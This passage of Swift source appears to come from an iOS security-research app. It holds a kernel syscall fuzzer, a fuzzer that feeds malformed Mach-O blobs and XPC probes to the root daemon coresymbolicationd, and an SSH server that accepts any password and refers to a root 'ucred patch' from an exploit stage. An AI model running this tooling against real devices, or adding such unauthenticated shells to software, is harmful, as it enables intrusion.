            var buf = [CChar](repeating: 0, count: cap)
            _ = spby_kfuzz_journal_dump(jpath, Int32(n), &buf, cap)
            return String(cString: buf)
        case "jbisect":
            let n = args.count > 1 ? (Int(args[1]) ?? 40) : 40
            let cap = 1 << 20
            var buf = [CChar](repeating: 0, count: cap)
            _ = spby_kfuzz_journal_dump(jpath + ".bisect", Int32(n), &buf, cap)
            return String(cString: buf)
        case "bisect":
            guard args.count >= 3, let lo = UInt64(args[1]), let hi = UInt64(args[2]) else {
                return "usage: ksysfuzz bisect <seq_lo> <seq_hi>\n"
            }
            if spby_kfuzz_bisect(jpath, lo, hi) != 0 {
                return "ksysfuzz bisect: could not start (already running?)\n"
            }
            return "ksysfuzz bisect started seq \(lo)...\(hi) — poll 'ksysfuzz status'\n"
        case "hits":
            let n = args.count > 1 ? (Int(args[1]) ?? 30) : 30
            let path = jpath + ".hits"
            guard let text = try? String(contentsOfFile: path, encoding: .utf8) else {
                return "ksysfuzz hits: none at \(path)\n"
            }
            let rows = text.split(separator: "\n", omittingEmptySubsequences: false)
            return "--- ksysfuzz hits (\(rows.count) records) ---\n"
                + rows.suffix(max(1, n)).joined(separator: "\n") + "\n"
        case "fdprobe":
            let cap = 8192
            var buf = [CChar](repeating: 0, count: cap)
            let n = spby_kfuzz_fdprobe(&buf, cap)
            return "ksysfuzz fdprobe: \(n) descriptors\n" + String(cString: buf)
        case "exclaves":
            guard args.count >= 2 else {
                return "usage: ksysfuzz exclaves <count-decimal-or-0x-hex>\n"
            }
            let raw = args[1]
            let count: UInt64?
            if raw.hasPrefix("0x") || raw.hasPrefix("0X") {
                count = UInt64(raw.dropFirst(2), radix: 16)
            } else {
                count = UInt64(raw)
            }
            guard let count else {
                return "ksysfuzz exclaves: invalid count '\(raw)'\n"
            }
            let path = docDir + "/exclaves_stats_probe.log"
            let cap = 2048
            var buf = [CChar](repeating: 0, count: cap)
            _ = spby_exclaves_stats_probe(count, path, &buf, cap)
            return String(cString: buf)
        case "indicator":
            let path = docDir + "/exclaves_indicator_api_probe.log"
            let cap = 2048
            var buf = [CChar](repeating: 0, count: cap)
            _ = spby_exclaves_indicator_api_probe(path, &buf, cap)
            return String(cString: buf)
        case "indicator-raw":
            let path = docDir + "/exclaves_indicator_raw_probe.log"
            let cap = 2048
            var buf = [CChar](repeating: 0, count: cap)
            _ = spby_exclaves_indicator_probe(path, &buf, cap)
            return String(cString: buf)
        case "one":
            guard args.count >= 2, let num = Int(args[1]) else {
                return "usage: ksysfuzz one <sysno> [iters] [seedhex]\n"
            }
            let iters = args.count > 2 ? (Int(args[2]) ?? 0) : 0
            let seed = args.count > 3 ? (UInt64(args[3], radix: 16) ?? 0) : 0
            if spby_ksysfuzz_start(jpath, "one:\(num)", 557, iters, seed) != 0 {
                return "ksysfuzz: could not start (already running?)\n"
            }
            return "ksysfuzz one:\(num) started iters=\(iters == 0 ? "all" : String(iters)) "
                + "seed=\(String(seed, radix: 16))\n  journal=\(jpath)\n"
        case "tone":
            guard args.count >= 2, let num = Int(args[1]) else {
                return "usage: ksysfuzz tone <trapno> [iters] [seedhex]\n"
            }
            let iters = args.count > 2 ? (Int(args[2]) ?? 0) : 0
            let seed = args.count > 3 ? (UInt64(args[3], radix: 16) ?? 0) : 0
            if spby_ksysfuzz_start(jpath, "tone:\(num)", 557, iters, seed) != 0 {
                return "ksysfuzz: could not start (already running?)\n"
            }
            return "ksysfuzz tone:\(num) (mach trap) started iters=\(iters == 0 ? "all" : String(iters)) "
                + "seed=\(String(seed, radix: 16))\n  journal=\(jpath)\n"
        case "start", "sweep", "all", "rand", "sysctl", "attr", "proc", "mach", "ioctl":
            var mode = "sweep"
            var rest: [String]
            if ["sweep", "all", "rand", "sysctl", "attr", "proc", "mach", "ioctl"].contains(sub) {
                mode = sub
                rest = Array(args.dropFirst())
            } else {
                rest = Array(args.dropFirst())
                mode = rest.count > 0 ? rest[0] : "sweep"
                rest = rest.count > 0 ? Array(rest.dropFirst()) : []
            }
            let maxn = rest.count > 0 ? (Int(rest[0]) ?? 557) : 557
            let iters = rest.count > 1 ? (Int(rest[1]) ?? 0) : 0
            let seed = rest.count > 2 ? (UInt64(rest[2], radix: 16) ?? 0) : 0
            if spby_ksysfuzz_start(jpath, mode, Int32(maxn), iters, seed) != 0 {
                return "ksysfuzz: could not start (already running?) — try 'ksysfuzz status'\n"
            }
            return """
                ksysfuzz started mode=\(mode) maxn=\(maxn) iters=\(iters == 0 ? "whole-mode" : String(iters)) seed=\(String(seed, radix: 16))
                  journal=\(jpath)
                  poll: ksysfuzz status    read-back: ksysfuzz journal
                  after a panic reboot the culprit batch is in \(jpath).prev
                """
        default:
            return Self.ksysfuzzHelp + "\n"
        }
    }

    // MARK: - csymfuzz — fuzz coresymbolicationd (uid-0 Mach-O/symbol parser)
    //
    // coresymbolicationd is a uid-0 daemon that accepts unsigned XPC dictionaries
    // from uid-501. All prior single-key probes returned `count = 0` (STATUS 96),
    // meaning the daemon accepted but found nothing to symbolicate. This command
    // drives a richer protocol-discovery + blob-fuzzing run:
    //
    //   Phase 1: systematically vary key shapes; look for `count > 0` (hit) or a
    //            response that differs from the baseline `{ count = 0; }` dict.
    //   Phase 2: send malformed Mach-O blobs with oversized length/count fields.
    //   Phase 3: send real-address probes — our own ASLR slide + actual symbol
    //            addresses — which should produce count > 0 if the protocol is pid+addrs.
    //
    // Crash oracle: service unreachable after the run = crash signal.
    //
    // Usage: csymfuzz [phase1|phase2|phase3|all]
    private func cmdCSymFuzz(args: [String]) -> String {
        let svc = "com.apple.coresymbolicationd"
        let phase = args.first ?? "all"
        // 'readlog' reads the step-debug log left by a phase4 crash.
        if phase == "readlog" {
            let p = "/tmp/csymfuzz_p4_debug.txt"
            if let d = FileManager.default.contents(atPath: p),
               let s = String(data: d, encoding: .utf8) {
                return "csymfuzz readlog:\n\(s)\n"
            }
            return "csymfuzz readlog: no log at \(p)\n"
        }
        var out: [String] = ["csymfuzz: target=\(svc) phase=\(phase)"]

        // Convenience: send one message and classify the full reply.
        // Returns a summary line. Marks a reply as INTERESTING when the XPC
        // `desc:` content is NOT the baseline `{ count = 0; }` reply.
        func probe(_ label: String, _ pairs: [(String, String)]) -> String {
            let reply = CMFdLeak.rawSend(service: svc, pairs: pairs, timeout: 4)
            let full = reply.joined(separator: " | ")
            // The `desc:` line contains the XPC-rendered reply dictionary.
            let descLine = reply.first(where: { $0.contains("desc:") }) ?? ""
            // Baseline response: "{ count = 0; }" — any deviation is interesting.
            let isBaseline = descLine.contains("count = 0") || descLine.contains("count=0")
            let isTimeout  = full.contains("timeout")
            let isError    = full.contains("type=error")
            // Anything other than a timeout, error, or baseline dict is worth noting.
            let interesting = !isBaseline && !isTimeout && !isError
            let crashed = !full.contains("type=")
            var tag = ""
            if crashed          { tag = "  *** NO REPLY (crash?) ***" }
            else if interesting  { tag = "  *** INTERESTING ***" }
            else if isTimeout   { tag = "  (timeout)" }
            let summary = descLine.isEmpty ? (reply.last ?? "(no reply)") : descLine
            return "  [\(label)] \(summary)\(tag)"
        }

        let ourPid = UInt64(getpid())
        let ourExec = Bundle.main.executablePath ?? "/usr/sbin/notifyd"

        // Phase 1: protocol discovery — varied key shapes.
        if phase == "phase1" || phase == "all" {
            out.append("\n--- Phase 1: protocol discovery ---")
            let p1: [(String, [(String, String)])] = [
                ("empty",           []),
                ("pid-only",        [("pid", "\(ourPid)")]),
                ("path-only",       [("path", ourExec)]),
                ("pid+addresses",   [("pid",      "\(ourPid)"),
                                     ("addresses","0x100000000,0x100004000")]),
                ("pid+arch",        [("pid", "\(ourPid)"), ("arch", "arm64e")]),
                ("type=symb+pid",   [("type", "symbolicate"), ("pid", "\(ourPid)")]),
                ("type=symz+pid",   [("type", "symbolize"),   ("pid", "\(ourPid)")]),
                ("op=symb+pid",     [("op",   "symbolicate"), ("pid", "\(ourPid)")]),
                ("request+pid",     [("request","symbolicate"), ("pid", "\(ourPid)")]),
                ("CSR_pid",         [("CSRemote_PID", "\(ourPid)")]),
                ("CSR_pid+addr",    [("CSRemote_PID", "\(ourPid)"),
                                     ("CSRemote_Addresses","0x100000000")]),
                ("CSR_path",        [("CSRemote_Path", ourExec)]),
                ("loadAddr+pid",    [("loadAddress","0x100000000"), ("pid","\(ourPid)")]),
                ("image+addrs",     [("image", ourExec),
                                     ("addresses","0x0,0x1000,0x2000")]),
                ("name+pid",        [("name","main"), ("pid","\(ourPid)")]),
                ("msgtype=1+pid",   [("messageType","1"), ("pid","\(ourPid)")]),
                ("msgtype=2+pid",   [("messageType","2"), ("pid","\(ourPid)")]),
                ("msgtype=3+pid",   [("messageType","3"), ("pid","\(ourPid)")]),
                ("domain+key",      [("domain","com.apple.dt.Xcode"),
                                     ("key","symbolicate")]),
                ("bundle-uuid",     [("uuid", Bundle.main.bundleIdentifier ?? ""),
                                     ("pid","\(ourPid)")]),
                // Known-path system binaries — /usr/bin/ls exists on disk.
                ("path=/usr/bin/ls",[("path","/usr/bin/ls")]),
                ("path=ls+addrs",   [("path","/usr/bin/ls"),
                                     ("addresses","0x0,0x1000,0x2000,0x4000")]),
                // libSystem is the most likely symbolication target.
                ("libSystem",       [("path","/usr/lib/libSystem.B.dylib"),
                                     ("addresses","0x0,0x1000")]),
                // Try "symbol" (singular) key.
                ("symbol+pid",      [("symbol","main"), ("pid","\(ourPid)")]),
                // Try numeric request types as strings.
                ("reqtype=0",       [("requestType","0"), ("pid","\(ourPid)")]),
                ("reqtype=1",       [("requestType","1"), ("pid","\(ourPid)")]),
            ]
            for (lbl, pairs) in p1 { out.append(probe(lbl, pairs)) }
        }

        // Phase 2: Mach-O blob fuzzing — oversized length/count fields.
        if phase == "phase2" || phase == "all" {
            out.append("\n--- Phase 2: Mach-O blob fuzzing ---")

            // Build a minimal arm64 MH_EXECUTE header (32 bytes).
            var macho = Data()
            func u32le(_ v: UInt32) {
                macho.append(contentsOf: [
                    UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF),
                    UInt8((v >> 16) & 0xFF), UInt8((v >> 24) & 0xFF)])
            }
            u32le(0xfeedfacf); u32le(0x0100000c); u32le(0)
            u32le(0x00000002); u32le(0); u32le(0); u32le(0x00200085); u32le(0)
            let machoHex = macho.map { String(format: "%02x", $0) }.joined()

            var machoOvf = Data(macho)
            machoOvf[16] = 0xff; machoOvf[17] = 0xff  // ncmds = 0xffff
            let machoOvfHex = machoOvf.map { String(format: "%02x", $0) }.joined()

            var machoSzOvf = Data(macho)
            machoSzOvf[20] = 0xff; machoSzOvf[21] = 0xff
            machoSzOvf[22] = 0xff; machoSzOvf[23] = 0xff  // sizeofcmds = MAX
            let machoSzHex = machoSzOvf.map { String(format: "%02x", $0) }.joined()

            let bigHex = String(repeating: "41", count: 65536)

            let p2: [(String, [(String, String)])] = [
                ("binary=macho",      [("binary",    "data:\(machoHex)")]),
                ("machHeader=macho",  [("machHeader","data:\(machoHex)")]),
                ("mach_header+load",  [("mach_header","data:\(machoHex)"),
                                       ("loadAddress","0x100000000")]),
                ("binary=ncmds-ovf",  [("binary",    "data:\(machoOvfHex)"),
                                       ("pid",       "\(ourPid)")]),
                ("binary=size-ovf",   [("binary",    "data:\(machoSzHex)"),
                                       ("pid",       "\(ourPid)")]),
                ("binary=zeros",      [("binary",    "data:\(String(repeating:"00",count:32))")]),
                ("binary=big",        [("binary",    "data:\(bigHex)"),
                                       ("pid",       "\(ourPid)")]),
                ("count=0xffff",      [("count",     "65535"), ("pid","\(ourPid)")]),
                ("length=0xffffffff", [("length",    "4294967295"), ("pid","\(ourPid)")]),
                ("naddrs=65535",      [("nAddresses","65535"), ("addresses","0x0"),
                                       ("pid","\(ourPid)")]),
            ]
            for (lbl, pairs) in p2 { out.append(probe(lbl, pairs)) }
        }

        // Phase 3: real-address probes using our own ASLR slide.
        // A valid pid+addresses request using real in-process addresses is the
        // most likely shape to produce count > 0 from coresymbolicationd.
        if phase == "phase3" || phase == "all" {
            out.append("\n--- Phase 3: real-address probes ---")

            // Get our actual load slide from dyld.
            typealias SlideFunc = @convention(c) (UInt32) -> Int
            let slideAddr: Int
            if let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY),
               let sym = dlsym(lib, "_dyld_get_image_vmaddr_slide") {
                let f = unsafeBitCast(sym, to: SlideFunc.self)
                slideAddr = f(0)   // slide for image index 0 (the main executable)
                dlclose(lib)
            } else {
                slideAddr = 0
            }
            let base: UInt64 = 0x100000000 &+ UInt64(bitPattern: Int64(slideAddr))
            out.append("  our slide=0x\(String(slideAddr, radix: 16)) base=0x\(String(base, radix: 16))")

            // Pick a few addresses near our load base.
            let addrsStr = [base, base+0x1000, base+0x4000, base+0x8000]
                .map { "0x\(String($0, radix: 16))" }.joined(separator: ",")

            // Also try the address of a known C symbol in libSystem.
            var libBase: UInt64 = 0
            if let lib2 = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY),
               let freeSym = dlsym(lib2, "free") {
                // Align down to page — approximate start of libSystem text
                let freeAddr = UInt64(UInt(bitPattern: freeSym))
                libBase = freeAddr & ~0xFFFF
                dlclose(lib2)
            }
            let libAddrsStr = [libBase, libBase+0x1000].map { "0x\(String($0, radix: 16))" }
                .joined(separator: ",")

            let p3: [(String, [(String, String)])] = [
                ("pid+real-addrs",    [("pid","\(ourPid)"), ("addresses", addrsStr)]),
                ("pid+base",          [("pid","\(ourPid)"), ("addresses","0x\(String(base,radix:16))")]),
                ("path+real-addrs",   [("path", ourExec), ("addresses", addrsStr)]),
                ("libSystem+addrs",   [("path","/usr/lib/libSystem.B.dylib"),
                                       ("addresses", libAddrsStr)]),
                ("libBase",           [("loadAddress","0x\(String(libBase,radix:16))"),
                                       ("pid","\(ourPid)")]),
                // Try "task" key with our own PID (coresymbolicationd may open
                // the task port itself given a PID, different from a sent port).
                ("task=pid",          [("task","\(ourPid)"), ("addresses", addrsStr)]),
                // Try the POSIX exec path as the "image" source.
                ("image=exec+addrs",  [("image", ourExec), ("addresses", addrsStr)]),
                // Try "dylib" key (may be the in-process image key).
                ("dylib+addrs",       [("dylib", ourExec), ("addresses", addrsStr)]),
            ]
            for (lbl, pairs) in p3 { out.append(probe(lbl, pairs)) }
        }

        // Phase 4: dladdr-guided real-address probe.
        // Use dladdr on known symbols to get verified path + load base + symbol
        // address, then send those to coresymbolicationd. This is the most
        // protocol-correct probe shape: a real binary path, its actual ASLR base,
        // and an address that IS a symbol in that image. If count > 0 we know the
        // protocol key names and address format.
        //
        // NOTE: Sending mach_task_self_ via XPC to a privileged daemon is blocked
        // by the iOS sandbox (SIGKILL). That approach is not used here.
        if phase == "phase4" || phase == "all" {
            out.append("\n--- Phase 4: dladdr-guided symbol probe ---")

            let symNames = ["malloc", "free", "strlen", "open", "getpid"]
            for symName in symNames {
                let rtldDefault = UnsafeMutableRawPointer(bitPattern: -2)
                guard let symAddr = symName.withCString({ dlsym(rtldDefault, $0) }) else {
                    out.append("  dlsym(\(symName)): nil — skipping")
                    continue
                }
                var dlInfo = Dl_info()
                guard dladdr(symAddr, &dlInfo) != 0,
                      let fname = dlInfo.dli_fname,
                      let fbase = dlInfo.dli_fbase,
                      let saddr = dlInfo.dli_saddr else {
                    out.append("  dladdr(\(symName)): failed — skipping")
                    continue
                }
                let fnameStr = String(cString: fname)
                let fbaseU64 = UInt64(UInt(bitPattern: fbase))
                let saddrU64 = UInt64(UInt(bitPattern: saddr))
                let snameStr = dlInfo.dli_sname.map { String(cString: $0) } ?? symName
                out.append("  dladdr: \(symName) @ 0x\(String(saddrU64,radix:16)) sname=\(snameStr)")
                out.append("          file=\(fnameStr) base=0x\(String(fbaseU64,radix:16))")

                // Try several key-name combinations for path/loadAddress/addresses.
                let addrHex = "0x\(String(saddrU64, radix:16))"
                let baseHex = "0x\(String(fbaseU64, radix:16))"
                let keyVariants: [(String, [(String, String)])] = [
                    ("path+loadAddress+addresses",
                     [("path", fnameStr), ("loadAddress", baseHex), ("addresses", addrHex)]),
                    ("image+loadAddress+addresses",
                     [("image", fnameStr), ("loadAddress", baseHex), ("addresses", addrHex)]),
                    ("path+loadAddress+addresses+pid",
                     [("path", fnameStr), ("loadAddress", baseHex), ("addresses", addrHex),
                      ("pid", "\(ourPid)")]),
                    ("binary_path+slide+addresses",
                     [("binary_path", fnameStr), ("slide", baseHex), ("addresses", addrHex)]),
                ]
                for (kname, pairs) in keyVariants {
                    out.append(probe("  \(symName)/\(kname)", pairs))
                }
            }
        }

        // Phase M: minimal Mach port right test — xpc_mach_send_create only, no connection.
        // Run as 'csymfuzz phaseM' to isolate xpc_mach_send_create availability.
        if phase == "phaseM" {
            out.append("\n--- Phase M: xpc_mach_send_create availability probe ---")
            let rdM = UnsafeMutableRawPointer(bitPattern: -2)
            if let pMS = dlsym(rdM, "xpc_mach_send_create") {
                typealias MachSCreate2 = @convention(c) (mach_port_t, UInt64) -> OpaquePointer?
                let machSC2 = unsafeBitCast(pMS, to: MachSCreate2.self)
                out.append("  xpc_mach_send_create: found at \(String(format: "0x%016llx", UInt(bitPattern: pMS)))")
                // Try with mach_task_self_ (send right to our own task port).
                let portObj = machSC2(mach_task_self_, 19) // 19 = MACH_MSG_TYPE_COPY_SEND
                if let portObj = portObj {
                    out.append("  xpc_mach_send_create(task_self, 19): non-nil -> SUCCESS")
                    // Get description of the resulting XPC object.
                    if let pDesc2 = dlsym(rdM, "xpc_copy_description") {
                        typealias CopyDesc2 = @convention(c) (OpaquePointer?) -> UnsafeMutablePointer<CChar>?
                        let copyDesc2 = unsafeBitCast(pDesc2, to: CopyDesc2.self)
                        if let d = copyDesc2(portObj) {
                            out.append("  object desc: \(String(cString: d))")
                            free(d)
                        }
                    }
                    if let pRel2 = dlsym(rdM, "xpc_release") {
                        typealias Void1b = @convention(c) (OpaquePointer?) -> Void
                        unsafeBitCast(pRel2, to: Void1b.self)(portObj)
                    }
                } else {
                    out.append("  xpc_mach_send_create(task_self, 19): nil — not available or not permitted")
                }
            } else {
                out.append("  xpc_mach_send_create: NOT in dyld shared cache (not available on this OS)")
            }
        }

        // Crash oracle: check service is still responding (send empty dict).
        if phase != "phaseM" {
            out.append("\n--- crash oracle ---")
            let postReply = CMFdLeak.rawSend(service: svc, pairs: [], timeout: 4)
            let postFull = postReply.joined(separator: " | ")
            if postFull.contains("type=dictionary") {
                out.append("service still responding (type=dictionary) — no crash")
            } else if postFull.contains("timeout") {
                out.append("*** SERVICE TIMED OUT after fuzz — possible crash / hang ***")
            } else {
                out.append("post-fuzz reply: \(postFull)")
            }
        }
        return out.joined(separator: "\n") + "\n"
    }

    private func cmdSysctl(args: [String]) -> String {
        guard let name = args.first else { return "sysctl: missing name\n" }
        var size = 0
        guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else {
            return "sysctl: \(name): unknown oid (errno \(errno))\n"
        }
        var buf = [UInt8](repeating: 0, count: size)
        guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else {
            return "sysctl: \(name): read failed (errno \(errno))\n"
        }
        let bytes = buf.prefix(size).filter { $0 != 0 }
        if bytes.allSatisfy({ $0 >= 0x20 && $0 < 0x7F }) {
            return "\(name): \(String(decoding: bytes, as: UTF8.self))\n"
        }
        if bytes.count <= 8 {
            var v: UInt64 = 0
            withUnsafeMutableBytes(of: &v) { dst in
                bytes.withUnsafeBufferPointer { src in
                    dst.copyMemory(from: UnsafeRawBufferPointer(src))
                }
            }
            return "\(name): \(v)\n"
        }
        return name + ": " + cstr(buf) + "\n"
    }

    // MARK: small helpers

    private func resolve(_ path: String) -> String {
        if path.hasPrefix("/") { return path }
        return cwd + "/" + path
    }

    private func pwName(_ uid: uid_t) -> String {
        guard let pw = getpwuid(uid), let n = pw.pointee.pw_name else { return String(uid) }
        return String(cString: n)
    }

    private func pwDir() -> String {
        if let pw = getpwuid(getuid()), let d = pw.pointee.pw_dir {
            return String(cString: d)
        }
        return cwd
    }

    private func grName(_ gid: gid_t) -> String {
        guard let gr = getgrgid(gid), let n = gr.pointee.gr_name else { return String(gid) }
        return String(cString: n)
    }

    /// C string out of a fixed char array / tuple, NUL-terminated or not.
    private func cstr<T>(_ value: T) -> String {
        var v = value
        return withUnsafeBytes(of: &v) { raw in
            var bytes: [CChar] = []
            for b in raw {
                if b == 0 { break }
                bytes.append(CChar(bitPattern: b))
            }
            bytes.append(0)
            return String(cString: bytes)
        }
    }

    private func tokenize(_ s: String) -> [String] {
        var toks: [String] = []
        var cur = ""
        var inQuote = false
        for ch in s {
            switch ch {
            case "\"":
                inQuote.toggle()
            case " ", "\t", "\r":
                if !inQuote {
                    if !cur.isEmpty { toks.append(cur); cur = "" }
                } else {
                    cur.append(ch)
                }
            default:
                cur.append(ch)
            }
        }
        if !cur.isEmpty { toks.append(cur) }
        return toks
    }
}

// MARK: - SSH session (one connection)

/// Drives one SSH connection through version exchange, KEX, userauth and
/// a single session channel. All state lives on `queue`.
private final class SSHSession: Identifiable {
    enum Phase {
        case versionExchange
        case inBand   // plaintext binary packets
        case encrypted   // after NEWKEYS
    }

    let id = UUID()
    private let conn: NWConnection
    private let queue: DispatchQueue
    private let log: (String) -> Void
    private var phase: Phase = .versionExchange
    private var buffer = Data()

    // KEX state
    private let hostSigningKey = Curve25519.Signing.PrivateKey()
    private var clientVersion: String = ""
    private var kexInitClient = Data()   // I_C: client KEXINIT payload (incl. msg byte)
    private var kexInitServer = Data()   // I_S: server KEXINIT payload (incl. msg byte)
    private var discardGuessedPacket = false
    private var seqSend: UInt64 = 0
    private var seqRecv: UInt64 = 0
    private var sendKey1 = Data()   // encrypts our payload (AEAD)
    private var sendKey2 = Data()   // encrypts our length field + keys tag
    private var recvKey1 = Data()   // decrypts client payload (AEAD)
    private var recvKey2 = Data()   // decrypts client length field + tag

    // Channel state (single session channel)
    private var clientChannel: UInt32 = 0
    private var channelOpen = false
    private var channelClosed = false
    private var sendWindow = 0
    private var outgoing = Data()
    private var shell: ShellLike?
    private var pendingInput = Data()
    private var closed = false

    var onEnd:  ((UUID) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    init(conn: NWConnection, clientVersion: String,
         log: @escaping (String) -> Void) {
        self.conn = conn
        self.clientVersion = clientVersion
        self.log = log
        self.queue = DispatchQueue(label: "spby.ssh.session.\(id.uuidString)")
    }

    func cancel() { cleanup() }

    func start() {
        log("session: start() entered")
        conn.stateUpdateHandler = { [weak self] state in
            guard let self = self else { return }
            if case .failed = state { self.cleanup() }
            if case .cancelled = state { self.cleanup() }
        }
        conn.start(queue: queue)
        conn.send(content: Data(SSH.version.utf8) + Data([0x0D, 0x0A]),
                  completion: .contentProcessed { _ in })
        receive()
    }

    // MARK: receive / parse

    private func receive() {
        conn.receive(minimumIncompleteLength: 1, maximumLength: 65536) {
            [weak self] data, _, _, error in
            guard let self = self else { return }
            if let d = data, !d.isEmpty { self.buffer.append(d) }
            if error != nil { self.cleanup(); return }
            if !self.parse() { return }   // fatal — cleanup() already ran
            self.receive()
        }
    }

    private func parse() -> Bool {
        while true {
            switch phase {
            case .versionExchange:
                guard let idx = buffer.firstIndex(of: UInt8(ascii: "\n")) else {
                    return buffer.count < 4096
                }
                let line = String(decoding: buffer[..<idx], as: UTF8.self)
                buffer.removeFirst(idx + 1)
                let trimmed = line.trimmingCharacters(in: .whitespacesAndNewlines)
                guard trimmed.hasPrefix("SSH-") else { continue }   // junk line
                guard trimmed.hasPrefix("SSH-2") else {
                    log("client version \(trimmed) not SSH-2 — closing")
                    return false
                }
                clientVersion = trimmed
                phase = .inBand
                continue

            case .inBand:
                guard buffer.count >= 4 else { return true }
                var length: UInt32 = 0
                for b in buffer.prefix(4) { length = (length << 8) | UInt32(b) }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad plaintext packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                // NB: Data's startIndex advances after removeFirst on Darwin
                let start = buffer.startIndex
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length)))
                buffer.removeFirst(4 + Int(length))
                seqRecv &+= 1
                guard let payload = unpack(rest) else { return false }
                if !handle(payload) { return false }
                continue

            case .encrypted:
                guard buffer.count >= 4 else { return true }
                guard let length = decryptLength(Data(buffer.prefix(4))) else {
                    log("could not decrypt packet length — closing")
                    return false
                }
                guard length >= 12, length <= SSH.maxPacketLength else {
                    log("bad encrypted packet length \(length) — closing")
                    return false
                }
                guard buffer.count - 4 >= Int(length) else { return true }
                let lenCt = Data(buffer.prefix(4))
                let start = buffer.startIndex
                // chachapoly wire packet = lenCt(4) + ct(length) + tag(16);
                // decryptPayload wants ciphertext AND tag, so take length+16.
                guard buffer.count - 4 >= Int(length) + 16 else { return true }
                let rest = buffer.subdata(in: (start + 4)..<(start + 4 + Int(length) + 16))
                buffer.removeFirst(4 + Int(length) + 16)
                guard let plaintext = decryptPayload(rest, lenCt: lenCt),
                      let payload = unpack(plaintext) else { return false }
                seqRecv &+= 1
                if !handle(payload) { return false }
                continue
            }
        }
    }

    /// Strip the padding-length byte and trailing padding.
    private func unpack(_ rest: Data) -> Data? {
        guard rest.count > 1 else { return nil }
        let padLen = Int(rest[rest.startIndex])
        guard padLen >= 4, rest.count > padLen else { return nil }
        return rest.dropFirst().prefix(rest.count - 1 - padLen)
    }

    // MARK: message handling

    private func handle(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        do {
            let first = payload.first.map(Int.init) ?? -1
            log("recv msg \(first) (\(SSH.name(first)), \(payload.count) bytes)")
            switch Int(try p.u8()) {
            case SSH.disconnect:
                cleanup()
                return false

            case SSH.ignore, SSH.unimplemented, SSH.debugMsg, SSH.extInfo:
                return true

            case SSH.serviceRequest:
                let service = try p.text()
                log("service request: \(service)")
                var reply = SSHPacket()
                reply.u8(UInt8(SSH.serviceAccept))
                reply.str(service)
                send(reply.data)
                return true

            case SSH.userauthRequest:
                let user = try p.text()
                _ = try p.text()                       // service name
                let method = try p.text()
                // Honest debug auth: accept "none" and "password" without
                // verification (the banner says so); anything else fails.
                let accepted = (method == "none" || method == "password")
                log("userauth: user=\"\(user)\" method=\"\(method)\" -> \(accepted ? "accept" : "reject")")
                if accepted {
                    // Banner must arrive BEFORE success: once the client sees
                    // SUCCESS it switches to the connection-protocol dispatch
                    // table and no longer handles USERAUTH_BANNER (53).
                    sendBanner()
                    send(Data([UInt8(SSH.userauthSuccess)]))
                } else {
                    var fail = SSHPacket()
                    fail.u8(UInt8(SSH.userauthFailure))
                    fail.str(Data("none,password".utf8))
                    fail.u8(0)
                    send(fail.data)
                }
                return true

            case SSH.kexInit:
                return handleKexInit(payload)

            case SSH.kexdhInit:
                return handleKexdhInit(payload)

            case SSH.newKeys:
                // Switch to encrypted. Sequence numbers are NOT reset —
                // OpenSSH continues counting across NEWKEYS.
                log("NEWKEYS received — switching to encrypted transport")
                phase = .encrypted
                return true

            case SSH.globalRequest:
                var req = SSHBuffer(payload)
                _ = try req.u8()
                _ = try req.text()
                let wantReply = try req.boolean()
                if wantReply {
                    send(Data([UInt8(SSH.requestFailure)]))
                }
                return true

            case SSH.channelOpen:
                return handleChannelOpen(payload)

            case SSH.channelRequest:
                return handleChannelRequest(payload)

            case SSH.channelData:
                guard try p.u32() == clientChannel else { return true }
                let data = try p.string()
                if let sh = shell, sh.isAlive {
                    log("channel data \(data.count) bytes -> pty")
                    sh.write(data)
                } else {
                    log("channel data \(data.count) bytes -> buffered (no shell yet)")
                    pendingInput.append(data)
                }
                return true

            case SSH.channelWindowAdjust:
                guard try p.u32() == clientChannel else { return true }
                let inc = Int(try p.u32())
                sendWindow += inc
                log("window adjust +\(inc) -> sendWindow=\(sendWindow)")
                flushOutgoing()
                return true

            case SSH.channelEof:
                log("channel EOF — closing client stdin")
                shell?.shutdownStdin()
                return true

            case SSH.channelClose:
                log("channel close — tearing the session down")
                shell?.terminate()
                var reply = SSHPacket()
                reply.u8(UInt8(SSH.channelClose))
                reply.u32(clientChannel)
                send(reply.data)
                cleanup()
                return false

            default:
                return true
            }
        } catch {
            log("bad message (payload \(payload.count) bytes) — closing")
            cleanup()
            return false
        }
    }

    private func sendBanner() {
        // The honest part: report the REAL uid. This only says "root"
        // once stage C's ucred patch has actually landed for this process.
        let uid = getuid()
        var info = "SPBY debug shell on \(machineID) — uid=\(uid)"
        if uid == 0 {
            info += " (root — stage C's ucred patch is live)\n"
        } else {
            info += " (NOT root — stage C's ucred patch has not landed)\n"
        }
        info += "No public-key verification, no PTY. Not a security boundary.\n"
        var banner = SSHPacket()
        banner.u8(UInt8(SSH.userauthBanner))
        banner.str(info)
        banner.str("")
        send(banner.data)
    }

    /// True when the client's algorithm lists contain everything we offer.
    /// We only speak one of everything, so this decides negotiation.
    private func kexMatchesUs(_ lists: [String]) -> Bool {
        guard lists.count >= 10 else { return false }
        let kex = lists[0].split(separator: ",").map(String.init)
        let hostKeys = lists[1].split(separator: ",").map(String.init)
        let encS2C = lists[2].split(separator: ",").map(String.init)
        let encC2S = lists[3].split(separator: ",").map(String.init)
        return kex.contains(SSH.kexAlgo)
            && hostKeys.contains(SSH.hostKeyAlgo)
            && encS2C.contains(SSH.cipherAlgo)
            && encC2S.contains(SSH.cipherAlgo)
    }

    private func handleKexInit(_ payload: Data) -> Bool {
        var p = SSHBuffer(payload)
        _ = try? p.u8()                     // type
        p.skip(16)                          // cookie
        var lists = [String]()
        for _ in 0..<10 { lists.append((try? p.text()) ?? "") }
        let firstFollows = (try? p.boolean()) ?? false

        // RFC 4253 §7.1: if the client guessed a first packet with
        // algorithms that don't match ours, silently discard that guess
        // and wait for the client to restart the exchange.
        discardGuessedPacket = firstFollows && !kexMatchesUs(lists)

        var reply = SSHPacket()
        reply.u8(UInt8(SSH.kexInit))
